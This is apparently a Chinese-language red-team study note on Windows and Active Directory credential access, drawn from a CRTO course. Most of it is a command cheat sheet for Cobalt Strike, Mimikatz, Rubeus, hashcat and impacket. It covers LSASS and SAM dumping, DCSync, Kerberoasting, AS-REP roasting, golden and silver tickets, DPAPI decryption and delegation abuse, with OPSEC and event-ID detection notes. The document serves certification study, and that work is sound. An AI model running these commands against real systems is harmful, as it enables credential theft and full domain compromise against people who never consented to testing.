# 06 - 凭证访问 (Credential Access)

> 来源: CRTO I Ch9 (Credential Theft), Ch10 (Password Cracking), Ch15 (DPAPI), Ch16 (Kerberos)

---

## 凭证窃取概述

### 凭证类型

| 类型 | 用途 |
|------|------|
| 明文密码 | 可直接用于所有身份验证方式 |
| NTLM 哈希 | Pass-the-Hash, 破解还原明文 |
| AES 密钥 | Kerberos 票据请求 (Overpass-the-Hash) |
| DCC (域缓存凭据) | 仅离线破解，不可 Pass-the-Hash |
| Kerberos 票据 (TGT/TGS) | Pass-the-Ticket |

---

## LSASS 凭据转储

### Mimikatz — sekurlsa::logonpasswords

```
beacon> mimikatz !sekurlsa::logonpasswords
```

- 从 LSASS 进程内存转储已登录用户的凭据
- 需要提升权限 (SYSTEM/High Integrity)
- **OPSEC**: 打开到 LSASS 的读取句柄 (PROCESS_VM_READ)
- 检测: Event ID 4656, AccessMask 0x1010, 目标 ObjectName 为 lsass.exe
- Windows 10+ 默认禁用 wdigest，明文密码不常见
- Cobalt Strike 简写: `logonpasswords`

### Mimikatz — sekurlsa::ekeys

```
beacon> mimikatz !sekurlsa::ekeys
```

- 转储当前登录用户的 Kerberos 加密密钥 (AES256/AES128/DES)
- 优先使用 AES256 密钥，与现代 Kerberos 身份验证流量一致
- **注意**: Mimikatz 可能将所有哈希错误标记为 des_cbc_md5
- 不会自动填充到凭据数据模型，需手动通过 View > Credentials > Add 添加

---

## SAM 数据库提取

### Mimikatz — lsadump::sam

```
beacon> mimikatz !lsadump::sam
# 或使用链式调用
beacon> mimikatz token::elevate ; lsadump::sam
```

- 提取本地 SAM 数据库中的 NTLM 哈希
- 仅包含本地账户 (如 Administrator)
- **OPSEC**: 打开 SAM 注册表配置单元句柄 (\\Registry\\Machine\\SAM)
- 检测: AccessMask 0x20019, ObjectName \\Registry\\Machine\\SAM
- 如果整个环境使用相同本地管理员密码，横向移动非常简单

---

## 域缓存凭据 (DCC)

### Mimikatz — lsadump::cache

```
beacon> mimikatz !lsadump::cache
```

- 从 SECURITY 注册表配置单元提取域缓存凭据
- 用于离线登录场景（漫游笔记本等）
- **限制**: 哈希格式非 NTLM，不能 Pass-the-Hash
- 仅可离线破解
- **OPSEC**: 打开 SECURITY 注册表配置单元句柄
- DCC 破解比 NTLM 慢数量级
- hashcat 格式: `$DCC2$#username#hash`

---

## Kerberos 票据提取

### Rubeus klist

```
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe klist
```

- 列出当前登录会话中所有 Kerberos 票据
- 提升后可列出所有登录会话的票据
- LUID (本地唯一标识符) 区分不同用户会话
- 服务名称为 krbtgt 的是 TGT (票据授予票据)
- 其他为 TGS (票据授予服务票据)

### Rubeus dump

```
# 提取特定用户的 TGT
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe dump /luid:0x7049f /service:krbtgt /nowrap
```

- 使用合法 Windows API 提取票据
- **不需要打开到 LSASS 的可疑句柄**
- 未提升时只能提取自己的票据
- 输出 base64 编码的票据

---

## DCSync

```
# Cobalt Strike 内置 dcsync 命令
beacon> dcsync DEV\krbtgt

# 使用 make_token + mimikatz
beacon> make_token DEV\nlamb F3rrari
beacon> mimikatz @lsadump::dcsync /user:DEV\krbtgt
```

- 利用目录复制服务 (DRS) 远程协议
- 从 DC 提取用户名和凭据数据
- **需要 GetNCChanges 权限** (通常仅域管理员)
- **OPSEC**: 检测 Event ID 4662
  - GUID: 1131f6aa-9c07-11d1-f79f-00c04fc2dcd2 (DS-Replication-Get-Changes)
  - GUID: 89e95b76-444d-4c62-991a-0facbeda640c (DS-Replication-Get-Changes-In-Filtered-Set)
- 复制流量正常仅在 DC 之间，非 DC 发起为异常

---

## Mimikatz 命令速查

| 命令 | 用途 | 权限要求 |
|------|------|----------|
| `sekurlsa::logonpasswords` | 转储已登录用户凭据 | SYSTEM |
| `sekurlsa::ekeys` | 转储 Kerberos 加密密钥 | SYSTEM |
| `lsadump::sam` | 提取本地 SAM 哈希 | SYSTEM |
| `lsadump::cache` | 提取域缓存凭据 | SYSTEM |
| `lsadump::dcsync /user:DOMAIN\user` | DCSync 攻击 | Domain Admin |
| `sekurlsa::tickets` | 显示内存中票据 | SYSTEM |
| `sekurlsa::dpapi` | 转储缓存的 DPAPI 主密钥 | SYSTEM |
| `dpapi::cred /in:... /masterkey:...` | 解密 DPAPI 凭据 blob | User/SYSTEM |
| `dpapi::masterkey /in:... /rpc` | 通过 RPC 获取主密钥 | 目标用户上下文 |

**Cobalt Strike 修饰符**:
- `!` — 执行前提升到 SYSTEM (如 `mimikatz !lsadump::sam`)
- `@` — 执行前模拟 Beacon 的线程令牌 (如 `mimikatz @lsadump::dcsync`)

---

## 密码破解 (Password Cracking Tips & Tricks)

### Hashcat 攻击模式

| 模式 | 参数 | 说明 |
|------|------|------|
| 字典攻击 | `-a 0` | 逐行尝试字典中每个密码 |
| 字典+规则 | `-a 0 -r rule.file` | 对字典基础词进行变换 |
| 掩码攻击 | `-a 3` | 基于位置控制密钥空间 |
| 组合攻击 | `-a 1` | 组合两个字典的单词 |
| 混合(字典+掩码) | `-a 6` | 在字典词后追加掩码 |
| 混合(掩码+字典) | `-a 7` | 在字典词前追加掩码 |

### 常用命令

```
# NTLM 字典攻击
hashcat -m 1000 -a 0 ntlm.txt rockyou.txt

# NTLM 掩码攻击 (大写+7小写+数字)
hashcat -m 1000 -a 3 ntlm.txt ?u?l?l?l?l?l?l?l?d

# Kerberoast 破解
hashcat -m 13100 hashes.kerberoast wordlist -r best64.rule

# ASREPRoast 破解
hashcat -m 18200 hashes.asreproast wordlist -r best64.rule

# NetNTLMv2 破解
hashcat -m 5600 hash.txt wordlist

# DCC 破解
hashcat -m 2100 dcc.txt wordlist
```

### 掩码字符集

| 字符 | 含义 |
|------|------|
| ?l | abcdefghijklmnopqrstuvwxyz |
| ?u | ABCDEFGHIJKLMNOPQRSTUVWXYZ |
| ?d | 0123456789 |
| ?s | 特殊字符 !"#$%&'()*+,-./:;<=>?@[\]^_`{\|}~ |
| ?a | ?l?u?d?s |
| ?1 | 自定义字符集 (-1 ?d?s) |

### 掩码文件示例 (.hcmask)

```
?u?l?l?l?l?l?l?l?d
?u?l?l?l?l?l?l?l?l?d
?u?l?l?l?l?l?l?d
```

### kwprocessor

- 生成键盘行走 (key-walk) 密码: qwer, asdf, zxcvbn 等
- 组件: Base characters, Keymaps, Routes
- 生成的字典需去重后使用

### 规则文件

- Hashcat 自带大量规则文件 (rules/ 目录中)
- 自定义规则: `$2$0$2$0` 在单词后追加 "2020"
- 字符切换: `u` 大写, `l` 小写, `c` 首字母大写
- 字符替换: `s` 替换 (如 sa@ 将 a 替换为 @)

---

## DPAPI (Data Protection API)

### 概述

- Windows 内置的加密/解密数据 blob 组件
- 加密密钥绑定到特定用户或计算机
- 应用:
  - **Windows 凭据管理器**: 存储 RDP 凭据等
  - **Google Chrome**: 存储网站凭据
  - **计划任务**: 存储运行凭据

### 凭据管理器

```
# 枚举保管库 (Vaults)
beacon> run vaultcmd /list

# 列出 Windows 凭据
beacon> run vaultcmd /listcreds:"Windows Credentials" /all

# 使用 Seatbelt
beacon> execute-assembly C:\Tools\Seatbelt\Seatbelt.exe WindowsVault
```

- 两个保管库: Web Credentials, Windows Credentials
- 保管库保存加密凭据记录和对加密 blob 的引用
- 凭据 blob 存储在: `C:\Users\<user>\AppData\Local\Microsoft\Credentials\`

### DPAPI 解密流程

```
凭据 blob (加密)
    ↓ 需要解密
主密钥 (Master Key) → 存储在 Protect 目录
    ↓ 主密钥本身也是加密的
两种解密方式:
  1. sekurlsa::dpapi (密钥缓存在 LSASS 中, 需要 SYSTEM)
  2. dpapi::masterkey /rpc (通过 MS-BKRP 从 DC 请求, 需要用户上下文)
```

### 解密步骤

**步骤 1: 找到凭据 blob**
```
beacon> ls C:\Users\bfarmer\AppData\Local\Microsoft\Credentials
# 输出: DFBE70A7E5CC19A398EBF1B96859CE5D
```

**步骤 2: 获取主密钥 GUID**
```
beacon> mimikatz dpapi::cred /in:C:\Users\bfarmer\AppData\Local\Microsoft\Credentials\DFBE70A7...
# guidMasterKey : {bfc5090d-22fe-4058-...}
```

**步骤 3a: 从 LSASS 缓存获取主密钥** (需要 SYSTEM)
```
beacon> mimikatz !sekurlsa::dpapi
# 查找匹配 GUID 的 MasterKey
```

**步骤 3b: 通过 RPC 获取主密钥** (需要用户上下文)
```
beacon> mimikatz dpapi::masterkey /in:C:\Users\bfarmer\AppData\Roaming\Microsoft\Protect\<SID>\<GUID> /rpc
```

**步骤 4: 解密凭据**
```
beacon> mimikatz dpapi::cred /in:C:\Users\bfarmer\AppData\Local\Microsoft\Credentials\DFBE70A7... /masterkey:<key>
# 输出: TargetName, UserName, Credential (明文)
```

---

## 计划任务凭据

- 计划任务可保存凭据以在无人登录时运行
- 凭据 blob 保存在: `C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials`
- 需要本地管理员权限解密
- 解密流程与用户凭据相同

---

## Kerberos 票据攻击

### Kerberoasting

```
# 枚举所有具有 SPN 的用户
beacon> powershell Get-DomainUser -LDAPFilter "(servicePrincipalName=*)" | select serviceprincipalname, samaccountname

# 选择性 Kerberoast
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe kerberoast /user:mssql_svc /simple /nowrap

# 破解
hashcat -m 13100 hash.txt wordlist
john --format=krb5tgs --wordlist=wordlist hash.txt
```

- 请求在域账户上下文下运行服务的 TGS
- TGS 使用服务账户密码派生的密钥加密
- **OPSEC**: 蜜罐账户带有虚假 SPN，触发 4769 事件
- **推荐**: 先枚举候选者再选择性 Kerberoast

### ASREP Roasting

```
# 查找未启用 Kerberos 预认证的用户
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asreproast /nowrap

# 破解
hashcat -m 18200 hash.txt wordlist
```

- 未启用预认证的用户可被请求 AS-REP
- 回复可使用 RC4 加密并在离线状态下破解
- **OPSEC**: 生成 4768 事件 (预认证类型为 0)

### Overpass-the-Hash (Pass-the-Key)

- 使用 NTLM 哈希或 AES 密钥请求 TGT
- 将 TGT 注入当前登录会话
- Rubeus asktgt 命令实现

### Pass-the-Ticket

- 提取已认证用户的 Kerberos 票据
- 将票据导入当前会话
- Rubeus ptt 命令: `Rubeus.exe ptt /ticket:<base64-ticket>`

### Golden Ticket

- 使用 krbtgt 账户的 NTLM 哈希
- 伪造任意用户的 TGT
- 需要: Domain SID, Domain Name, krbtgt NTLM hash

```
mimikatz # kerberos::golden /user:Administrator /domain:dev.cyberbotic.io /sid:S-1-5-21-... /krbtgt:<ntlm> /id:500
```

### Silver Ticket

- 使用目标服务账户的 NTLM 哈希
- 伪造特定服务的 TGS
- 不需要 DC 交互
- 需要: Domain SID, Domain Name, Target Service, Service Account NTLM hash

```
mimikatz # kerberos::golden /user:Administrator /domain:dev.cyberbotic.io /sid:S-1-5-21-... /target:sql-2.dev.cyberbotic.io /service:MSSQLSvc /rc4:<ntlm> /id:500
```

### DCSync

```
# Cobalt Strike
beacon> dcsync DEV\krbtgt

# impacket
impacket-secretsdump user:'pass'@DC_IP

# mimikatz
mimikatz # lsadump::dcsync /user:DEV\krbtgt
```

- 模拟 DC 复制行为提取凭据
- 需要: GetNCChanges 权限 (Domain Admins 等)
- 检测: Event 4662 + 相应 GUID

---

## 无约束委派 (Unconstrained Delegation)

```
# 查找配置无约束委派的计算机
beacon> powershell Get-DomainComputer -Unconstrained

# 监控并提取 TGT
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe monitor /targetuser:DC-2$ /interval:10

# 提取指定 TGT
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe dump /luid:... /service:krbtgt /nowrap
```

- 无约束委派计算机缓存访问其的任何用户 TGT
- **域控制器始终允许无约束委派**
- 利用: 入侵配置无约束委派的计算机 → 提取缓存 TGT
- 可用工具强制计算机认证: SpoolSample, SharpSystemTriggers, PetitPotam

---

## 约束委派 (Constrained Delegation)

```
# 查找约束委派
beacon> execute-assembly C:\Tools\ADSearch\ADSearch\bin\Release\ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes dnshostname,samaccountname,msds-allowedtodelegateto --json

# S4U 攻击
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe s4u /impersonateuser:nlamb /msdsspn:cifs/dc-2.dev.cyberbotic.io /user:sql-2$ /ticket:<TGT-base64> /nowrap
```

- 限制服务器可代表用户访问的服务
- 需要: 受信任委派主体的 TGT
- S4U2Self: 为自己获取任意用户的 TGS
- S4U2Proxy: 将 TGS 用于目标服务

---

## Impacket 凭证工具速查

```
# secretsdump (远程 SAM/LSA/NTDS 转储)
impacket-secretsdump DOMAIN/user:pass@target
impacket-secretsdump -hashes :<ntlm> DOMAIN/user@target

# GetNPUsers (ASREP Roast)
impacket-GetNPUsers -request -dc-ip DC_IP DOMAIN/user

# GetUserSPNs (Kerberoast)
impacket-GetUserSPNs -request -dc-ip DC_IP DOMAIN/user -outputfile hashes

# ticketer (Golden/Silver Ticket)
impacket-ticketer -nthash <ntlm> -domain-sid <SID> -domain <DOMAIN> -spn <SPN> Administrator

# DCSync via secretsdump
impacket-secretsdump -just-dc-user krbtgt DOMAIN/admin:pass@DC_IP
```

---

## OPSEC 注意事项

1. **LSASS 句柄**: 打开 LSASS 的 PROCESS_VM_READ 句柄被 Event 4656 记录
2. **SAM/SECURITY 句柄**: 打开注册表配置单元被 Event 4656 记录
3. **DCSync**: 非 DC 的复制流量是明显的异常 (Event 4662)
4. **Kerberoasting**: 请求大量 TGS 可能触发蜜罐检测 (Event 4769)
5. **Rubeus vs Mimikatz**: Rubeus 使用合法 WinAPI，不需要打开可疑 LSASS 句柄
6. **DPAPI RPC**: 通过 MS-BKRP 不需要提权，比 sekurlsa::dpapi 更隐蔽
7. **AES > NTLM**: 优先使用 Kerberos AES 密钥，与现代身份验证流量一致
